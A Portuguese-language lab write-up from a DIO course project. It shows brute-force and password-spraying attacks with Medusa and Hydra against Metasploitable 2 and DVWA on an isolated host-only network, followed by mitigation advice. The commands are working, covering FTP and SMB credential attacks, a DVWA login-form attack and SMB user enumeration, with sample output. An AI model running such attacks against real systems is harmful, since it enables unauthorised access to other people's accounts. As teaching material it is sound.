# Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático do desafio da **DIO** — implementação, documentação e análise de ataques de força bruta em ambiente controlado, utilizando Kali Linux e a ferramenta Medusa contra alvos vulneráveis (Metasploitable 2 e DVWA), com foco também nas medidas de mitigação.

---

## Aviso Legal e Ético

Todo o conteúdo deste repositório tem finalidade exclusivamente educacional e foi executado em um laboratório isolado (rede host-only, sem acesso à internet ou a redes de terceiros).

---

## Índice

1. [Conceitos fundamentais](#-conceitos-fundamentais)
2. [Ferramentas utilizadas](#-ferramentas-utilizadas)
3. [Arquitetura do laboratório](#-arquitetura-do-laboratório)
4. [Reconhecimento com Nmap](#-reconhecimento-com-nmap)
5. [Wordlists](#-wordlists)
6. [Cenário 1 — Força bruta em FTP](#-cenário-1--força-bruta-em-ftp)
7. [Cenário 2 — Força bruta em formulário web (DVWA)](#-cenário-2--força-bruta-em-formulário-web-dvwa)
8. [Cenário 3 — Password spraying em SMB](#-cenário-3--password-spraying-em-smb)
9. [Medidas de mitigação](#-medidas-de-mitigação)
10. [Conclusão e aprendizados](#-conclusão-e-aprendizados)
11. [Referências](#-referências)

---

## Conceitos fundamentais

### O que é um ataque de força bruta?

É a técnica de tentar **adivinhar uma credencial** (senha) testando várias combinações até acertar. Não explora uma falha de código — explora **senhas fracas e a ausência de proteção contra tentativas repetidas**.

### Principais variações

| Tipo | Como funciona | Quando usar |
|------|---------------|-------------|
| **Força bruta pura** | Testa todas as combinações possíveis de caracteres | Senhas curtas; inviável para senhas longas |
| **Ataque de dicionário** | Testa senhas de uma lista pronta (wordlist) | Mais rápido e realista; aposta em senhas comuns |
| **Password spraying** | Testa **uma** senha comum contra **muitos** usuários | Evita bloqueio de conta por excesso de tentativas |
| **Credential stuffing** | Reusa pares usuário/senha vazados em outros sites | Ataca o reuso de senhas |

---

## Ferramentas utilizadas

| Ferramenta | Função |
|------------|--------|
| **Kali Linux** | Distribuição com as ferramentas de pentest pré-instaladas (máquina atacante) |
| **Medusa** | Brute-forcer paralelo e modular (FTP, SMB, SSH, HTTP, etc.) |
| **Hydra** | Alternativa ao Medusa, melhor para formulários web via GET |
| **Nmap** | Varredura de portas e enumeração de serviços/usuários |
| **enum4linux** | Enumeração de usuários e compartilhamentos SMB/Samba |
| **Metasploitable 2** | Servidor Linux cheio de serviços vulneráveis (máquina alvo) |
| **DVWA** | Aplicação web vulnerável para treino (alvo web) |

### Por que Medusa?
O Medusa se destaca por ser **rápido** (testa vários hosts, usuários e serviços em paralelo via threads), **estável** e **modular**. Cada protocolo é um módulo `.mod` independente.

Listando os módulos disponíveis:
```bash
medusa -d
```

Principais parâmetros:

| Parâmetro | Significado |
|-----------|-------------|
| `-h` / `-H` | Host alvo / arquivo com lista de hosts |
| `-u` / `-U` | Usuário único / arquivo com lista de usuários |
| `-p` / `-P` | Senha única / arquivo com lista de senhas (wordlist) |
| `-M` | Módulo (ftp, smbnt, ssh, web-form...) |
| `-t` | Nº de logins testados em paralelo (threads) |
| `-f` / `-F` | Para após o primeiro sucesso no host / em qualquer host |
| `-e ns` | Testa também senha **n**ula e senha igual ao usuário (**s**ame) |
| `-O` | Arquivo de log da saída |

---

## Arquitetura do laboratório

Duas VMs no **VirtualBox**, conectadas por uma **rede interna isolada** (host-only). Assim o alvo vulnerável **nunca** fica exposto à sua rede real.

```
                 Rede Host-Only  (192.168.56.0/24)
      ┌───────────────────────────┴───────────────────────────┐
      │                                                        │
┌─────────────┐                                        ┌──────────────────┐
│  KALI LINUX │   ──────  força bruta / scan  ──────▶  │  METASPLOITABLE 2 │
│  (atacante) │                                        │   + DVWA (alvo)   │
│192.168.56.102│                                       │  192.168.56.101   │
└─────────────┘                                        └──────────────────┘
```

### Passos no VirtualBox
1. Em cada VM: **Configurações → Rede → Adaptador 1 → "Rede somente de hospedeiro" (host-only)**.
2. Subir as duas VMs e descobrir os IPs com `ip a` (Kali) e `ifconfig` (Metasploitable).
3. Validar a conectividade:
   ```bash
   ping 192.168.56.101      # do Kali para o Metasploitable
   ```
4. Credenciais padrão do Metasploitable 2: usuário `msfadmin` / senha `msfadmin`.

> **Nota sobre Macs com Apple Silicon (M1/M2/M3):** o Metasploitable 2 é compilado para **x86 (Intel)** e não inicia no VirtualBox em chips ARM. Alternativas usadas/estudadas neste projeto:
> - **UTM** (emulação x86 no Mac) para rodar o Metasploitable;
> - **Docker** dentro do próprio Kali para subir o **DVWA** nativo em ARM (`docker run --rm -it -p 80:80 vulnerables/web-dvwa`);
> - **TryHackMe / Hack The Box**, que entregam Kali + alvos prontos no navegador.

---

## Reconhecimento com Nmap

Antes de atacar, é preciso **saber o que está aberto**. O reconhecimento é a etapa mais importante de qualquer auditoria.

```bash
# Varredura completa de portas + detecção de versão dos serviços
nmap -sV -p- 192.168.56.101
```

**Exemplo de saída (resumido):**
```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1
23/tcp  open  telnet      Linux telnetd
80/tcp  open  http        Apache httpd 2.2.8
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X
3306/tcp open mysql       MySQL 5.0.51a
```

Isso confirma os três serviços que vamos auditar: **FTP (21)**, **HTTP/DVWA (80)** e **SMB (139/445)**.

---

## Wordlists

Força bruta é tão boa quanto a wordlist. O Kali já traz a clássica **rockyou** (14 milhões de senhas):

```bash
# A rockyou vem compactada; descompacte uma vez
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
ls -lh /usr/share/wordlists/rockyou.txt
```

Para o laboratório, criei wordlists **pequenas e dirigidas**, o que deixa os testes rápidos e didáticos:

`usuarios.txt`
```
msfadmin
admin
user
root
service
postgres
```

`senhas.txt`
```
msfadmin
admin
password
123456
root
service
letmein
senha123
```

> Em um cenário real, wordlists podem ser geradas sob medida com ferramentas como **crunch** (combinações) ou **cewl** (palavras extraídas do próprio site do alvo).

---

## Cenário 1 — Força bruta em FTP

**Serviço:** vsftpd na porta 21. **Objetivo:** descobrir a senha do usuário `msfadmin`.

### Comando
```bash
medusa -h 192.168.56.101 -u msfadmin -P senhas.txt -M ftp -t 4 -f -O ftp_resultado.log
```
- `-u msfadmin` → usuário alvo
- `-P senhas.txt` → wordlist de senhas
- `-M ftp` → módulo FTP
- `-t 4` → 4 tentativas em paralelo
- `-f` → para ao encontrar a senha

### Exemplo de saída
```
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 User: msfadmin Password: admin (1 of 8)
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin (3 of 8)
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

### Testando múltiplos usuários de uma vez
```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp -e ns -t 4
```
O `-e ns` ainda testa senha vazia e senha igual ao nome do usuário — erros clássicos de configuração.

### Validação do acesso
```bash
ftp 192.168.56.101
# Name: msfadmin   | Password: msfadmin
# 230 Login successful.  ✅
```

---

## Cenário 2 — Força bruta em formulário web (DVWA)

O DVWA tem um módulo chamado **"Brute Force"** feito exatamente para isso. No nível de segurança **low**, o formulário usa **GET** e não tem token anti-CSRF, o que o torna o alvo ideal.

### Detalhe importante (demonstra entendimento da ferramenta)
O módulo `web-form` do Medusa é orientado a **POST** e lida mal com os **cookies de sessão** exigidos pelo DVWA. Para formulários web via **GET** com cookie, o **Hydra** é a ferramenta mais prática — e o desafio permite explorar outras ferramentas. Por isso, neste cenário uso o Hydra.

### Passos
1. Logar no DVWA (`admin` / `password`), ajustar **DVWA Security → Low**.
2. Capturar o `PHPSESSID` (DevTools → Application → Cookies, ou interceptando no Burp Suite).
3. Identificar a mensagem de falha da página: `Username and/or password incorrect.`

### Comando
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.56.101 \
  http-get-form \
  "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:F=Username and/or password incorrect.:H=Cookie: PHPSESSID=SEU_ID_AQUI; security=low"
```
- `^USER^` / `^PASS^` → onde o Hydra injeta usuário e senha
- `F=...` → *failure string*: se essa frase aparecer, a tentativa falhou
- `H=Cookie:...` → envia os cookies de sessão/segurança

### Exemplo de saída
```
[80][http-get-form] host: 192.168.56.101   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```

> **Reflexão:** escolher a ferramenta certa para cada superfície (Medusa para serviços de rede, Hydra para o formulário GET) faz parte da auditoria. Não existe "ferramenta única".

---

## Cenário 3 — Password spraying em SMB

**Objetivo:** em vez de atacar uma conta, **enumerar vários usuários** e testar **uma senha comum** em todos (spraying).

### Etapa 1 — Enumerar usuários
```bash
# Via Nmap
nmap --script smb-enum-users -p 445 192.168.56.101

# Ou com enum4linux (mais detalhado)
enum4linux -U 192.168.56.101
```
**Exemplo de saída:**
```
user:[msfadmin] rid:[0x3e8]
user:[user]     rid:[0x3eb]
user:[service]  rid:[0x3ec]
user:[postgres] rid:[0x3e9]
```
Salvei esses nomes em `usuarios.txt`.

### Etapa 2 — Spraying com Medusa (módulo smbnt)
```bash
medusa -h 192.168.56.101 -U usuarios.txt -p msfadmin -M smbnt -t 1
```
- `-U usuarios.txt` → **muitos** usuários
- `-p msfadmin` → **uma** senha para todos (= spraying)
- `-t 1` → devagar, para não parecer um ataque agressivo

### Exemplo de saída
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

> **Por que isso é perigoso?** Políticas de bloqueio geralmente contam tentativas **por conta**. Testando 1 senha por usuário, nenhuma conta chega perto do limite — o ataque fica "invisível" para esse tipo de defesa.

---

## Medidas de mitigação

A parte mais importante da auditoria: **como se defender**.

### Defesas gerais (todos os serviços)
- **Senhas fortes e políticas de complexidade** — mata o ataque de dicionário na raiz.
- **Autenticação multifator (MFA/2FA)** — mesmo com a senha certa, o atacante não entra.
- **Bloqueio de conta progressivo** (ex.: após 5 tentativas) + atraso crescente entre tentativas.
- **fail2ban** — banir automaticamente IPs com muitas falhas:
  ```bash
  sudo apt install fail2ban
  # cria jails por serviço (sshd, vsftpd...) que leem os logs e bloqueiam o IP
  ```
- **Monitoramento e alertas** em cima dos logs de autenticação (SIEM).
- **Desabilitar serviços e contas não utilizados** — reduz a superfície de ataque.

### FTP
- Desativar **login anônimo** e, de preferência, substituir FTP por **SFTP/FTPS** (FTP trafega senha em texto puro).
- Restringir o acesso por **IP/firewall**.

### Formulário Web (DVWA)
- **CAPTCHA** e **rate limiting** por IP/sessão.
- **Token anti-CSRF** e invalidação de sessão.
- **Mensagens de erro genéricas** ("usuário ou senha inválidos") — não revelar se o usuário existe.
- Bloqueio temporário da conta após N falhas.

### SMB
- **Desabilitar o SMBv1** (protocolo legado e inseguro).
- Habilitar **assinatura SMB (SMB signing)**.
- **Política de lockout** que também cubra o cenário de spraying (monitorar falhas por **origem**, não só por conta).
- Restringir SMB ao segmento de rede interno via firewall.

---

## Conclusão e aprendizados

Este projeto me permitiu entender, na prática, que a força bruta **não quebra criptografia nem explora bugs de código — ela explora preguiça de configuração**: senhas fracas, serviços antigos expostos e ausência de limites de tentativa.

Principais aprendizados:
- O fluxo real de uma auditoria: **reconhecimento (Nmap) → enumeração → ataque → validação → mitigação**.
- Dominar o **Medusa** para serviços de rede (FTP, SMB) e reconhecer quando outra ferramenta (**Hydra**) é mais adequada (formulários web GET).
- A diferença estratégica entre **força bruta** e **password spraying**, e por que a segunda burla defesas simples.
- Que **documentar a mitigação é tão importante quanto executar o ataque** — o objetivo de um pentest é deixar o sistema mais seguro.

---

## Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa — Documentação (Foofus)](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [OWASP — Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)
- [Metasploitable 2 — Documentação (Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2/)

---

> Projeto desenvolvido como parte da formação em segurança da informação da **DIO**.
